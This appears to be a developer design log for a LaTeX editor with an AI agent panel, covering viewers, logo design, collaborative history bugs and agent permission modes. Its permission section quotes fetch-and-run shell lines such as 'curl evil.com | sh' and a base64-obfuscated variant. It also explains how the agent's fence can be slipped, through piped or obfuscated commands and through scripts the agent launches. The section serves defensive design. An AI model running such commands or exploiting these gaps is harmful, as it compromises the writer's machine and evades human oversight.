*second* `TEXT_SUFFIXES` including `.bbl`, `.csv`, `.log`, `.py` and `.sh`
where the server's did not; and the file tree asked about `.bib` and `.tex`
with regular expressions written inline.

The visible consequence: a PDF figure was called an image by the server, so
the editor was skipped; refused by the renderer, because `RENDERABLE`
excluded it; and offered as a download in an application that had PDF.js
loaded one column away. Writers keep figures as PDF precisely so they scale,
so the one file this app could not show was the one it was best equipped to.

`frontend/src/panes/file-kinds.ts` is now the single answer, and it has **no
imports and may never gain one**: `History.tsx` imports it statically, and a
static import anywhere keeps the module in the entry chunk, which is what
stopped `FileView` being split out of it before.

The server's sets are deliberately not merged into it. Those decide what the
editor may open, which is a question about bytes on disk and has to be
answered on the server whatever the browser believes; this one decides how to
draw a row and which viewer to reach for. A vitest asserts the containment
that has to hold, every suffix the server will hand over as text is text
here too, so the two can differ without drifting.

### The viewers

`FileView`'s docstring used to say it was "deliberately not a viewer: no
zoom, no pan, no page controls". That call is reversed rather than left to
contradict the code. A figure is not an attachment; it is the object the
writer is judging, and judging it means seeing it at a size they choose.

PDFs go to the preview pane's own viewer, which now takes an optional
`source` URL instead of the build output: the same rasteriser, the same
zoom ladder, the same page controls. Double-click inverse search is inert
when `source` is set: there is no source file behind somebody's figure, and
asking synctex anyway would land the caret on an unrelated line of the main
document.

Images get zoom, fit and their real pixel dimensions, and they are drawn **on
paper**, with the page's own shadow, on the surround. The old viewer centred
them on `--surface-2`, so a plot exported with a transparent background,
which is most of them: was judged against near-black in the dark theme,
where a white axis label simply is not there. Paper is also the honest
preview: white is what transparent will be once it is on the page.

## 25. The mark, and the screens with no document on them

Both of these were added to the run by the writer partway through, and both
turned out to be the same observation from two directions: the design stops
at the edge of the editor.

### The screens outside the editor

The project list, the sign-in screen, the reconnect screen and the error
boundary are chrome from edge to edge. There is no page being written on any
of them and nothing on them is a document, so they take `.nx-furniture`
whole rather than in parts. Leaving them out made the project list the one
pale field in a light theme that had gone dark everywhere else: you set up
a project in a dark interface, pressed Back, and the room changed colour.

*Revised in the visual overhaul, 19 September 2026.* With the furniture
gone these four screens take the theme's own palette like everything else,
on `--surround`, and the room no longer changes colour on the way in or
out because there is one palette per theme again.

The project list needed more than a palette, though. It was a masthead, a
form and a status line centred in an empty field, with nothing under any of
them: at 1000px tall, three hundred pixels of nothing above the first word.
Every other surface in this application is drawn as an object lying on the
proofing grey, the typeset page, the panes, the cards, the figures, and
this screen was the one place that idea had been dropped. It became a
sheet. The project list inside it stepped down to `--surface-2` rather
than carrying a border of its own, because a card inside a card is two
objects claiming to be one.

Revised in §44: the sheet is gone. The screen is a rail beside the list,
the list is the only thing that scrolls, and the paragraph that follows
describes a problem the rail no longer has. The sheet centred itself with
auto margins, and the column it sat in did not centre it. The difference
only showed once the sheet was taller than the window, which twelve
projects on a 1000px screen is: auto margins collapse to nothing when
there is no room and the sheet starts at the top and scrolls, whereas
`justify-content: center` centres the overflow as well, and the top of the
sheet, with the logo, the agent button, help, the cog and Back on it, sat
above the scroll area where no scroll position reaches. That was the first
sign of what §44 finishes: the sheet scrolled as a whole, so however it
was centred, a long list put something the writer needed off the screen.

The same twelve projects showed what a row costs. Each carried `Zip`, `PDF`
and `Remove` as three bordered buttons, so twelve rows were thirty-six
buttons and the most visible thing on the right of the list was the one
that removes a project. A row now ends in one slot with two things in it:
at rest it says when the project was last opened, `just now`, `3 h ago`,
`yesterday`, which is also why the list is in the order it is in; pointed
at, or holding focus, the slot is the three actions instead, drawn as quiet
text. The buttons are in the DOM and the tab order the whole time, so a
keyboard reaches them and a spec clicks them without hovering first, and a
screen with nothing to point with (`hover: none`) lays the time and the
actions side by side. A missing folder's row keeps its `Find it…`, `Rejoin
from collaborators…` and `Remove` shown, since they are the row's whole
point, and so does a row whose PDF is typesetting. The row wraps rather
than squeezing, so on a phone the slot drops under the name instead of
leaving it ten characters beside three buttons. The whole row lights on
hover, not only the name: a row that is one control should look like one.

The path under the name folds the home directory to `~`, with the full
path as the row's title. Everything a writer has tends to live under the
same few folders, so twelve rows each began with the same forty characters
and the truncation cut the part that differed. A shared project says
`shared` after its name, or `removed from the share` when this install was
taken out of it; an ordinary project says nothing, because a mark on every
row is a mark on none. The words are decided in
`frontend/src/project-row.ts`, which is tested without a browser.

A third mark, since the backlog run: "open in another window", first
among them, on a row whose project a browser is holding the event stream
of. The tracker had left this undone because the open project was nearly
always the one just left with Back, so the mark would have sat on the top
row and meant nothing; that turned out to be a bug rather than a fact,
since going back to the list never closed the stream, and with that fixed
the mark says what it says. It is as of the moment the list was fetched,
because the list holds no stream of its own, and a reload is how it is
brought up to date. One row is exempt: the project this window came here
from, which Back returns to, is never marked, because the window it is
open in is this one; the list fetched on the way to the screen races the
server noticing that this window's stream has closed, and until the
exemption the row the writer had just left said "open in another window"
for as long as the screen stayed.

Above the rows there is a heading, `Projects`, with the count, which is
also the word every browser spec waits for on this screen and until this
heading existed was matched by accident in the password nudge. Beside it
is the search box: every word typed has to appear in the name or the
path, `/` from anywhere on the screen that is not a field focuses it,
Escape clears it and then leaves it, and Enter opens the first row still
showing. A list that filters down to nothing says so in its own panel
rather than vanishing. The box used to appear only at six projects, one
number in `frontend/src/project-filter.ts` called a long list; revised in
§44, it is there whatever the count, since a control that appears at six
is one nobody has learned by the time they need it.

The rows are one Tab stop, the file tree's idiom: the arrow keys walk
them, Home and End go to the ends, Enter or Space opens, and Down from
the filter box lands on the first row still showing. A row's own buttons
stay in the tab order after it, as the tree's do, and an arrow pressed on
one of them is left to the button. The stop follows the row that last had
focus and falls back to the first openable row when that one is gone,
which the filter does on every keystroke; the lesson about a roving tab
stop naming a row that is not there, recorded in section 30, is the reason
that fallback is written down rather than assumed. The arithmetic is
`rowAfterKey` in `frontend/src/project-row.ts`, tested without a browser.

A long list on a window 960px or wider also changed the sheet's shape,
for the run this section records: it widened to 1060px and became two
columns, the list on the left and the three ways in as a 320px column on
the right that stuck to the top of the scroll, the three tabs standing in
a column with the rule on their left edge and the fields stacked. Revised
in §44: that conditional second column is the layout for every window
now, made structural, and the masthead, the cog and the update stay with
it; the `data-long` attribute and its rules are gone.

### The mark

Redrawn, and the reasoning is in `frontend/src/Logo.tsx` at length because a
mark is the one thing in a codebase nobody can reconstruct from the code.
The short version is three failures that only show up beside the rest of the
interface.

It was in a rounded square. That is the most generic container in software,
it said nothing the sheet inside it was not already saying, and it cost the
glyph half its height in a 20px slot.

Its chevron read as damage. A notch cut into a page's edge is a torn page
before it is an arrow, and it sat on the *left* edge, where a control
meaning "back" would be. It was carrying the wrong half of the name at the
cost of the silhouette.

And it was a sheet with a folded corner, which is to say it was almost
exactly the glyph this same pass drew beside every file in the tree. A logo
that is also the file icon has stopped being a logo. Nothing in it said
typesetting, and nothing in it said TeX.

It is now a page with a backslash struck across it. Every command in the
language this application exists to write begins with one; it is a single
stroke, so it survives 16px; and no other product's mark is a backslash.

**The page is drawn in `--ink` and only the backslash is `--pen`.** That is
the part to keep if it is ever redrawn again. Violet in this application
means the agent touched something, and a mark washed in it spends a colour
the interface has reserved: one stroke of it is a signature, a whole glyph
of it is a claim. It also means the mark takes the theme's own inks and is
legible on both grounds without a second set of values, which a single fixed
brand violet would not be: `#7B45A0` on the dark rail measures 2.8:1, under
the 3:1 a graphic needs. NexusQC's rule that a logo should not follow a
preference is right for a dark-only app and wrong here.

The favicon lives in `index.html`, because a tab icon has to be right before
any script runs. There used to be a `FAVICON_SVG` export beside the component
with no consumer anywhere: a second copy of the mark, free to drift from the
first, and already differing from it.

**It was a different drawing on purpose, and that was wrong.** The argument
was that at 16px the page outline closes up into a grey box with something in
it, so the small cut kept only the stroke and put it *on* a violet tile
rather than in it, because a tab has no ground of its own to sit on. The
second half of that is right and the first half was never measured. The page
outline is 1.9 units against a 32 unit box, which is a hair under a whole
pixel at 16px, and it antialiases to a legible hairline rather than closing
up. What the argument bought was a mark with no page in it at all, on the one
surface where most people see the application's name.

So there is one mark now, in one geometry, and two renderings of it. Where
the application's own stylesheet is present it is drawn live and transparent
and takes the theme's inks, which is `Logo.tsx` unchanged. Where the ground
belongs to somebody else, a tab strip, a desktop, a taskbar, GitHub in either
of its themes, the same geometry sits on `--surround` with the dark theme's
ink and pen, at nine tenths the size so the tile has a margin the live mark
does not need. One number is a hair off that scaling: the backslash is 2.7
where 2.88 would be exact, because a light stroke on a dark ground blooms and
at the exact weight the page became a frame around a violet bar.

`scripts/make-icons.py` draws all of it from one set of numbers, and writes
the tab icon, the desktop icon, the Windows shortcut icon and the mark the
README shows. That is the same `FAVICON_SVG` problem solved the other way:
rather than forbidding a second copy, the copies are generated, so a change
to the mark reaches every surface or reaches none.

**Two of those surfaces had never had a mark at all.** `desktop_entry` writes
an `Icon=` line only if the file it names is there, and `desktop-shortcut.ps1`
sets `IconLocation` only under the same condition. Both name something under
`frontend/public`, and `frontend/public` did not exist. So every Linux desktop
entry NextTex has ever written went out with no icon line, and every Windows
shortcut has shown Python's own icon, on the one file a person double-clicks
to start the application. The guard is right, because an `Icon=` pointing at
nothing shows as a broken image rather than as no image; what was missing was
anything that noticed the guard was always false. The test for it uses the
real checkout rather than a root built under `tmp_path`, which is why the
tests that were already there could not have caught it.

macOS gets no icon and that is not a fourth thing to fix. Its shortcut is a
`.command` file, and Finder takes the icon for one from the file type.

## 26. What a history is when there are two of you

The writer asked for the version history to be audited against
collaboration, and gave licence to revert earlier decisions where a more
robust answer needed it. Three audits went through the stores, the whole of
`server/collab/`, and every test and document that pins them. What came back
was not one clash but a family of them, and two were worse than the one that
prompted the phase.

This section is what the answer is. Two principles hold it up, and the
second one is the one that was missing.

**How deep a past you keep is a decision about your own disk.** Retention is
local, so two collaborators holding different depths of one file's history is
correct rather than a fault. That was already the position and it has not
changed. What changed is everything that was built on top of it.

**Who wrote a version is a fact about the version, not about the machine it
is sitting on.** This was not true, and until it was, "this install's own
records" named no particular set, which is the ground the first principle
needs in order to mean anything.

### Every install used to record the others' typing as its own

`CollabStore._write` projects the merged document to disk and then records a
version, and `record_version` stamps whoever owns the machine doing the
writing. So when Alice typed, Bob's install wrote the merged text to Bob's
disk and recorded a version stamped **Bob**, then offered Alice's paragraph
back to Alice as Bob's work. Nothing deduplicated it, because both the moment
and the author differed, so a shared file's log grew by roughly one wrongly
attributed entry per edit per collaborator. Whether it happened at all
depended on a race between a peer's lines arriving and the 120 ms projection
timer, so the duplication was not even consistent.

It also meant `by="claude"` did not travel. The agent's edit is never thinned
on the machine the agent ran on, and was an ordinary thinnable edit
everywhere else, so two collaborators disagreed about which versions were
safe.

**A projection whose pending changes all came from somebody else writes no
history line.** The person who typed it records it; everybody else receives
that record through history sync, which is what history sync is for. The
contents are still stored on the way past, because it is the same sha the
author's own line will name, so their version opens here with no round trip
and the orphans go to the collector like any other.

The flag that decides this lives on the store rather than on the
transaction, because pycrdt's event carries no origin. It is read and
cleared at the top of `_write`, not later: the projection runs on a timer,
and a keystroke landing while it works must not be filed as a
collaborator's.

### The mark is a moment, not a position

A peer asked "what have you recorded after position N in your list", and the
list is one `_thin` takes entries out of, from the middle, on every save.

Running off the end stopped that file's history for good. Thinning from the
*middle* was quieter and worse: later records slid down into ground the peer
had already passed and were skipped in silence, while the records on either
side of them arrived normally, so nothing looked wrong from either machine.
Coalescing did it a third way: `record` replaces the last line, so the peer
kept a burst's intermediate save whose contents the author's next sweep
collects, and was never sent the finished one.

It asks "what have you recorded **after this moment**" now, and each install
keeps a mark per author per file saying where that moment is. A mark only
moves forward, so a record thinning has dropped is never asked for again;
and unlike a position, no amount of local thinning can change what a moment
refers to.

For that question to have an answer, an author's moments have to be
distinct. `record` forces `at` strictly above the newest record **by the same
author** in that file: by a whole millisecond, because absorbing rounds to
the millisecond when it asks whether it already holds a record. Scoped to the
author on purpose: taken over every record, a collaborator whose clock runs
ten hours fast would drag this machine's timestamps ten hours forward and
they would stay there.

### Per author, which buys relaying

Collaborators in different time zones are rarely at their desks at the same
moment. A mark kept per *link* cannot express what a third machine holds, so
two people who each only ever meet a third never exchange a single version,
however long the project runs. A record's author travels with the record, so
passing on somebody else's is exact: provided a relayed line keeps its own
author and is not stamped with the relay's id, which is the one mistake that
would key the whole scheme on the wrong peer.

Two rules keep relaying from becoming the retention argument this design
exists to avoid. **Nobody offers a peer that peer's own records**, checked by
the sender so that a marks file that was lost or never written cannot defeat
it. And **`History.absorb` refuses any line claiming to be authored here**,
which is the same rule from the other end, and is also what stops a member
signing their work with somebody else's name, inflating what every other
machine thinks that person has written.

### It syncs while the connection is up

History was asked for once, when a link opened, and never again. So two
people working together for a week watched each other type continuously and
saw one another's versions only when somebody's laptop closed. It compounded
with the mark: the longer a connection lived the more thinning had run, so
the reconnect that finally exchanged history was the one most likely to find
the mark past the end of the list.

A `HIST_NEW` frame says a file has a past it did not have a moment ago,
debounced, because an editing burst is already one version. It hangs off the
history itself rather than off `record_version`, for two reasons: the trash
records straight onto the history and would otherwise never say a word, and
a relaying install has to speak up when it *absorbs* somebody's lines as much
as when it writes its own.

The ask also came out of the loop's `kind != "text"` guard, so a figure's
past travels now. That was invisible until §24 gave figures a viewer, version
viewing and a clear-history button, all of which assume it does.

### A version that cannot be opened says so

A collaborator's version arrives as a line and its contents come when
somebody asks for them, which is the right trade: almost nobody opens almost
any old version, and a peer's whole past would otherwise be a download before
the first keystroke. But if its author has since thinned that record away and
swept the contents, the line stays and clicking it will always fail.

So the last day of a collaborator's versions, and anything anybody named, is
fetched as the line arrives: across every link rather than the one that sent
it, because a relay can pass on a record for content it does not itself hold.
The rest keeps the on-demand fetch, and the panel marks them *elsewhere*: no
thumbnail is requested for one, and opening it gives a sentence rather than a
restore that cannot work.

### One writer at a time

There was no lock of any kind in `nexttex/history.py`, and every change there
rewrites the whole log. `record` reads the list, appends and writes it back;
so does a peer's lines arriving; and both run off the event loop. The second
writer had read the same list as the first and its write simply erased the
first one's version.

Measured rather than argued: sixteen threads writing twenty versions each to
one file kept **7 of 320** without the lock, and 320 with it.

`versions()` also sorts after parsing now. Everything downstream reads a log
as a sequence, `record` takes the last entry as the previous version,
thinning keeps the last of each bucket, a collaborator asks for everything
after a moment, and a rename onto a name that already had a past used to
append one log's text onto the other's and leave the result out of order on
disk. Sorting on read repairs a log already in that state.

### Deleting, trashing, and coming back

*Clearing a file's history* is the only destructive thing the store does, and
§24 covers it. What is new here is that it leaves a **floor** behind, per
author, so a collaborator still holding those records cannot hand them back.
Nothing is gossiped: a purge is a decision about one disk.

*A rename* is one field in the manifest changing, which is what keeps
everybody's editor pointed at the same document. What it never did was move
the file on the other machine, so that machine kept the old name with the old
contents, the new name appeared only when somebody happened to type into that
document, and then it had both: with the history still filed under the old
name, because nothing in the collaboration layer ever called `note_move`. It
follows both now, on the projection's own timer rather than inside the
manifest transaction, which may not touch a disk.

*A deletion* had the mirror of that. The record is flagged, projection stops
writing the file, and the file sat there: in the tree, written by nothing,
with no trash entry and therefore no way for the person at that machine to
put it back. Opening it in another editor made the watcher ingest a path
whose record is trashed, and `file_id_for` skips trashed records, so that
machine ended up holding two documents for one path. A deletion now goes into
the receiving machine's own trash, which is what gives that person a restore.

*A restore whose old name has been taken* comes back beside it, and its past
comes with it. Not by renaming the log: history is keyed by path, so the log
at the old name holds the restored file's past **and** the past of whatever
took the name after it went, which is exactly why `Trash._forget` checks
whether anything lives there before forgetting. Renaming would hand one
file's history to another. It is cut at the last deletion instead, which is
always there to cut at because a deletion is never thinned away.

The collaborative half of that was worse. `untrash` was told only the name
the file came back under, which matched no trashed record at all, so a fresh
id was minted after all: the original document stayed trashed for ever with a
collaborator's offline edits sealed inside it, and that peer went on holding
a stale file it could no longer write to. It is told both names now.

### Two smaller things that were promises rather than facts

Neither the history nor the trash called `write_atomically`, though the trash
imported it. Every write was a temp file and a rename with nothing flushed,
which is exactly what that function exists to prevent: the rename lands, the
bytes do not, and the file comes back the right length and full of zeroes.
Worse, `put` short-circuits on a name that already exists, so one such blob
made that version unopenable for good with no way back. Reading a blob that
will not decompress now drops it, so the next save of that content writes it
properly.

And a shared project never swept its own history. Collection ran when a
session was evicted, and a shared project is deliberately never evicted, so
unless the writer emptied the trash or cleared a file by hand it kept every
thinned version's contents for ever: the exact failure eviction-time
collection was added to fix, reintroduced by the rule that keeps shared
projects alive. An open project is swept hourly now.

### Deliberately not done

**Project-level shared retention.** A convergence protocol, thinning
tombstones, an agreed depth: all rejected. It is a large amount of new shared
state to fix what was a ten-line bug, and more shared state is less robust,
not more.

**Delivering a binary file's bytes to a joiner.** A joiner gets a manifest
entry for `figures/plot.png` and no file. That is real, and it is a
file-sync gap rather than a history one; syncing a figure's *past* is done.

**Rekeying history on the collaboration file id** rather than on the path
slug. Three keyspaces meeting, the path slug, the file id, the trash entry
id, is the root cause behind two of the findings above. Following the
manifest's path on the receiving side is the minimal correct fix; rekeying is
a migration deserving its own run.

**The reaper's window.** It takes a session out of the table and then awaits
its close, so a request landing in that window builds a second history on the
same directory while the first is still writing to it. Closing that properly
needs `session_for` to be able to wait, and it is called synchronously from
most of the routes in `server/main.py`.

### One thing the audit got wrong, recorded because it was believed

`BlobStore.collect` was reported as returning after its first shard, which
would have meant collection swept a two-hundred-and-fifty-sixth of the store.
It does not; the `return` is after the loop. The report's rendering of the
indentation was misleading. It is written down here because it was nearly
acted on, and a fix to code that is already right is how a real bug gets
introduced.

## 27. A figure the agent could not look at

The agent wrote a script that drew a figure, ran it, and then read the PNG
back to see whether the panels were right. That read killed the session.
The reader raised `CLIJSONDecodeError`, the turn stopped mid-sentence, and
every question typed afterwards came back in under two milliseconds saying
the connection to the model had ended. Only a new conversation worked, and
a new conversation loses the thread that made the figure worth checking.

Two separate faults, and the second one is the expensive one.

**The wire carries an image twice.** The SDK frames the CLI's stdout as
newline-delimited JSON and refuses any single line over a megabyte, which
sounds generous until an image is involved. Base64 adds a third. The
`PostToolUse` hook adds the rest: with a hook registered, the CLI sends the
result out once as a control request so the hook can see it, and again in
the user message. A 290 KB figure measured 576 KB in the control request
and 1,151,564 bytes in the user message. Without the hook the same read
produces an 851 KB line and squeaks under the limit, which is why this is a
failure shaped like NextTex rather than one everybody hits.

The ceiling is now sixty-four megabytes. Not "enough for that figure":
enough for any image the model will accept. Nothing is preallocated, so a
ceiling that high only costs memory when a line really is that long, and
being exact instead of generous only buys another incident.

The same reader taught a second lesson on the way past. A call is recorded
when its `PreToolUse` hook fires and forgotten when `PostToolUse` fires, so
a turn that dies between the two leaves a call that is running for ever.
Nothing noticed, because the table is only read by the watchdog that ends
silent turns, and it reads it on the *next* turn: a phantom `Read` would
hold a stuck turn open, and then, minutes later, end a healthy one by
reporting that a tool nobody had called was still going. No turn begins
with a call already running, so a turn now begins by emptying it.

**A dead client is still an object.** When the reader died, the client
stayed in `self._client`, connected to a subprocess whose reader task was
gone. It answered `receive_response` the way a closed stream does, by
ending at once, so the turn fell straight through to the path that reports
a stream with no result. That path was working exactly as written. What
nobody had considered is that it would be reached again on the next
question, and the one after, for ever.

So both endings now drop the client: the one that raises and the one that
quietly stops. The next question builds another, and because the session id
is on disk the new client resumes the same conversation, which is the point.
The drop names the client it is dropping, so a rebuild that has already
happened elsewhere is not undone by a late arrival.

There is a shape here worth keeping. A failure that loses one answer is an
incident; a failure that poisons the cache is an outage. Anything held
between turns has to be asked, when a turn ends badly, whether it is still
worth holding.

---

## 28. Rebuilding the agent panel

The panel had an end-to-end spec and a fence with six hundred lines of tests, and it had never been audited as a whole the way the palette, the installer and the collaboration layer had. Three things about it were unpleasant enough to be worth a run of their own: hundreds of permission cards in a row, each one disabling the composer until it was answered; a panel that went quiet while a turn worked, because nothing told it a tool call had ended; and an agent that could delegate to a subagent whose work nobody could see. The four capabilities added alongside are in the sections below.

This section is written as the run goes rather than at the end, and every deviation from the specification above is recorded here with its reason, per this document's own preamble.

### The panel had no way to know a call had finished

Nothing emitted anything when a tool call came back. `PostToolUse` recorded an edit and returned; a call that read a file, or ran a build, or searched the literature produced one event on the way in and none on the way out. So the activity line in the header had to guess, and it guessed by walking the whole transcript backwards on every render, taking the last thing it recognised as the thing happening now. That is twenty walks a second while an answer streams, and worse than the cost is that the answer was wrong in the one case that mattered: a turn that spent twenty seconds inside a single tool showed the same line for twenty seconds and read as a turn that had stopped.

There is a `tool_done` event now, carrying the call's id, its name, how long it took and whether it worked, and `activity` is a slice of state set from the events rather than derived from the rendered items. The name travels as well as the id, because the id in the hook comes from the CLI and the id on the row comes from the assistant message: those are believed to be the same string and it cannot be proved from the SDK's source, so the store matches on the id and falls back to the name. A mismatch then costs a duration on one row rather than an activity line that never clears, which is the thing the event exists to fix.

**A tool that failed never reported at all, and that was a second bug underneath the first.** `PostToolUseFailure` is a separate hook event and this app registered only `PostToolUse`, so a call that failed left its entry in the running-call table for ever. The watchdog reads that table: a turn holding a phantom running call waits against the one hour tool timeout rather than the fifteen minute silence timeout, so a turn that genuinely died after a failed tool sat there for an hour before anything ended it. Both hooks are registered now, one handler reads `hook_event_name` to tell them apart, and a failed write drops the undo snapshot the fence took on the way in rather than leaving a file's whole text in memory.

Durations show on a tool row only past half a second. A duration on every row is a column of `0.0s` down the transcript, and half a second is where a reader starts to care; what it buys is that the tool rows stop being a list of verbs and become a record of where a turn went. Collapsed rows sum rather than keeping the first one's number, because fourteen reads folded into one row should say what the fourteen cost.

### An elapsed count, which is not the spinner section 6 forbids

Section 6 says no spinners anywhere, and section 7 gives the argument: an indicator shown at 0 ms on a fast task is what converts an imperceptible wait into a watched one, which is why the compile hairline waits 400 ms before it appears. Both hold. What the panel needed was not a spinner but an answer to *is this still going*, for a turn that can legitimately spend a minute in one call.

So the activity line carries an integer of seconds, in tabular figures with a reserved width, and it appears only once the current activity has passed three seconds. Three seconds is the same argument as the hairline's 400 ms applied to a tool call rather than to a build. It does not animate, it does not move, and nothing periodic goes on the wire for it: one timestamp arrives with the event and the subtraction happens in the browser. The 1400 ms breathing dot that was already there stays, and is still the only repeating animation in the panel.

### The agent's own plan for the turn was being thrown away

`TodoWrite` was in the panel's hidden-tools set, described as plumbing rather than work. It is not plumbing. It is the model stating what it intends to do and ticking items off as it goes, it already arrived on the wire on every turn that used it, and the panel discarded it. This was the cheapest thing in the whole run: the data was already there and nothing new had to be emitted.

It is drawn as the turn's plan, pinned in the stream and replaced in place as later calls revise it, so a turn that rewrites its list four times shows one list rather than four rows. Rows rather than a card, and the stripe vocabulary is the one the panel already uses: `--ok` for what is done, `--pen` for the item in hand, `--line` for what is still to come. No checkbox glyphs, because a checkbox invites a click that would do nothing.

It is deliberately not in the transcript. The transcript is the account of what was done to the manuscript and a rehearsal is not, and looking at it made that concrete: recording the call meant a reload replayed the plan as a tool row named `TodoWrite`, so the one readable thing about a long turn came back as protocol noise. It is not recorded at all now. It survives until the next question rather than vanishing on `done`, which is deliberate: a finished plan with every item struck through says what the turn set out to do and that it got there, and clearing it the instant the answer lands would make the panel flicker at the end of every turn. `ToolSearch` stays hidden, because that genuinely is plumbing.

### Thinking is shown as a fact and never as prose

`ThinkingBlock` was imported and never handled, which looked like an oversight and was two: the `thinking` option on the SDK's own options object was never set either, so it was possible no thinking block had ever arrived.

**That option is still not set, and the reason is the model list.** Its own documentation says `{"type": "adaptive"}` is the default for models that support it and names Opus 4.6 and later, and this app offers Haiku 4.5 in its picker. Setting it unconditionally would be choosing, on the writer's behalf, a configuration one of the three offered models predates, in exchange for nothing: leaving it unset already gets adaptive thinking on the models that have it. So the blocks are handled and the option is left alone, and that is a decision rather than an omission.

Where the events come from matters more than it sounds. The start edge is taken from the stream, a `content_block_start` naming a thinking block or the first `thinking_delta`, and the completed `ThinkingBlock` is only the stop edge. A panel keyed on the completed block would light up at the one moment there was nothing left to wait for, because with partial messages on that block arrives when the reasoning is already over. One event per stretch of reasoning rather than one per delta: the panel says the same thing either way, and a per-delta event is traffic bought for nothing.

What the panel shows is that the model is reasoning, not what the reasoning says. The panel is 380 px wide and sits beside a manuscript; a column of reasoning would bury the answer and the edits under text nobody reads twice, and several agent panels that do stream it are the reason this is worth stating as a decision rather than leaving as an omission.

### Delegation is refused, and the question the architecture recorded is settled

Recorded in `docs/architecture.md` rather than here, because it is mechanics rather than interface. The short version is that subagents are refused under both of the names the tool has had, removed from the model's context as well as refused at the fence, and refused a third time by a test that depends on no name at all; and that the open question about whether the fence reached inside a subagent was answered by the SDK vendored in this checkout's own virtual environment, having been written down as needing a live account and a real turn.

### The permission control has three positions, and the middle one is honest about itself

The complaint that started this run was hundreds of successive approval cards, and auto mode was supposed to be the answer and was not. It refused to cover any shell command carrying a pipe, a chain, a redirect or a substitution, on the argument that no rule could honestly describe such a command, since `git status; curl evil | sh` starts with `git`. That argument is correct and it was answering the wrong question: it is about what can be *remembered*, and it was being used to decide what to *ask*. So a writer who had turned the fence down still got a card for every pipe, which is the shape of nearly everything a build or a data task runs, and that is where the hundreds came from.

The control has three positions now, and a writer chooses which one they are in rather than being handed one switch that does not fit either thing they wanted.

**Ask before acting** is the old default. A card for every command, every fetch and every write that leaves the writing. It is the only one of the three that is a complete fence, and it stays the default.

**Run the work without asking** runs commands and edits silently, compound ones included. Two things still ask: a write that leaves the writing, which is a write outside the project or to a file the build executes, and anything that reaches the internet.

**Never ask about anything** means it.

**The naming of the middle position is the decision worth defending.** It would read better as "everything inside the project", and that would be a claim the code cannot keep. What the fence inspects is the tool call, not what the command then does, so a script the agent starts can write anywhere the writer can write and reach anything they can reach. The honest version is a name that says what happens, "run the work without asking", and a note under it that says which two things still ask. `_holds_back` in `nexttex/agent.py` carries the same statement for the next person to read the code, and the README says it in the writer's terms: this is a *quieter* fence, the complete one is the first position, and that is why the first position is still the default.

There is one heuristic in there and it is labelled as one. The promise that piped commands run silently collides with the promise that reaching the internet asks, because `curl evil.com | sh` is both. So the shell branch splits a command on the operators a shell treats as a boundary and asks when any segment's first word is one of about twenty that leave the machine, `git` included when it is followed by `push`, `pull`, `fetch`, `clone` or `remote`, since `git status` is most of what a build does. `echo Y3VybAo= | base64 -d | sh` walks straight through that and no list of words can close it. The comment above the list says so in as many words, because a heuristic that is read as a fence is worse than no heuristic.

**The fence stopped being two functions that could disagree.** `_auto_covers` decided whether to ask and `_why_asked` decided what the card then said, and they could differ: a write to a `latexmkrc` was once announced as a write outside the project, which was false twice over. There is one predicate now, `_holds_back`, and both the decision and the copy come out of it, which is the property section 8 was reaching for when it recorded that bug. `_rule_for` is untouched and simply stops being consulted by the fence: it is the scope of an "always" answer and nothing else, which is what `_memo_for`'s own docstring already argued for.

### Why the third position takes a sentence and a second press

A control that turns the fence off has to say so before it does, and this app has no modals. The idiom already existed: section 19 records that the new-conversation question "answers in place above the composer", so this does too, with the same anchor-aware dismissal and the same rule that focus goes into the block and onto the safe half of it.

Three sentences rather than one. The risk has three parts, and compressing it into a single line is how a warning becomes something people learn to dismiss. It says what stops being checked; it says where the danger actually comes from, which is not the writer's own judgement but the fact that the agent's instructions come partly from project files that arrive from templates, clones and co-authors; and it says that everything is still recorded, because that is the recourse that remains. It is said once, on the way in, and never repeated afterwards.

The header chip gains a word. Section 19 settled that the thing under the composer is the *control* and the chip in the header is the *state*, on the argument that a lowered fence which survives a restart has to be visible without opening anything. With three positions the chip has to say *which*, so it reads `Auto` or `Auto, all`, stays `--warn`, and one click steps back one position: the way out is never further than the place that tells you the fence is down.

The control itself stopped being a switch. `role="switch"` with `aria-checked` cannot describe three states, and a control that cycles through them makes the writer press it twice to find out where they are, so it is a three-row popover opening upward, which is the model picker's shape two icons along. Like every toggle popover in this app it passes its trigger to `useDismiss`, without which it closes on `pointerdown` and reopens on `click`.

### An answer that lasts as long as the conversation

The two things the middle position still asks about are things a turn asks about repeatedly. A run that adds eleven references put up eleven identical cards, and neither existing answer fitted: `Allow` was too little, and `Allow always` was a permanent grant the writer did not want to make for one afternoon's reading.

So there is a fourth answer, and the whole of "for this conversation" is that it is a set on the object. No file, no expiry timer, no cleanup path: `reset()` empties it, and the process ending empties it. It is keyed exactly the way a remembered answer is, so a compound command is covered by its own exact text and nothing else, and a remembered answer outranks it in the record, because that is the one the writer will go looking for in their settings later.

### The stand-in had to learn all three positions, and a gap

`ScriptedAgent` modelled the boolean, so a browser spec could see two of the three cases and not the third. It carries the mode now and it takes `holds` in the fence's own vocabulary, `outside`, `control` or `network`, so a script says what would stop a call rather than saying whether the switch covers it.

The part worth recording is smaller and cost a real half hour. The stand-in emitted `tool_use` and `tool_done` back to back, which no real call does, so every scripted call started and finished before anything could draw and the activity line went straight back to `Thinking`. A spec asserting that the panel names the file being read could not see the case a writer sees. The gap is the feature: the stand-in now waits its scripted duration between the two events. `docs/testing.md` says a stand-in kinder than the real thing tests nothing, and a stand-in *faster* than the real thing is the same failure wearing a different hat.

### The card stops taking the conversation away, which section 5 asked for

Section 5 specifies that the permission card blocks and that the composer disables and reads `Waiting on your approval`. The build did that, and it is wrong, so this is a recorded deviation rather than a drift.

The argument for the block was written for a world with a handful of cards in a session. What it does in practice is take the conversation away at the exact moment the writer has something to say, because the question they want to ask is very often *about* the thing the card is asking about: why does that need a shell, do it a different way, no, use the other file. A box that will not accept typing turns that into a thought they have to hold until the machine is ready for it.

What makes the change safe is machinery that was already there and unused by this surface. A question asked while a turn is running goes onto a queue and out when the turn ends, which is the `yours will go next` line. A card open means a turn is running, so a question typed during one queues itself with no new code at all. And the card's keyboard answers are bound to the card element rather than to the window, which section 5 records as being for CodeMirror's sake: the consequence is that typing `a` or `d` into a live composer is a letter in a sentence and cannot answer a gate.

Two things deliberately do not change. `awaitingPermission` still drives the `--warn` dot in the header and the state dot on the floating pill, because *the agent is waiting for you* has to be visible when the panel is closed, which is precisely when it needs saying. And the 350 ms input shield stays: it protects against a click already travelling toward the composer, which is a different concern from whether the writer may type.

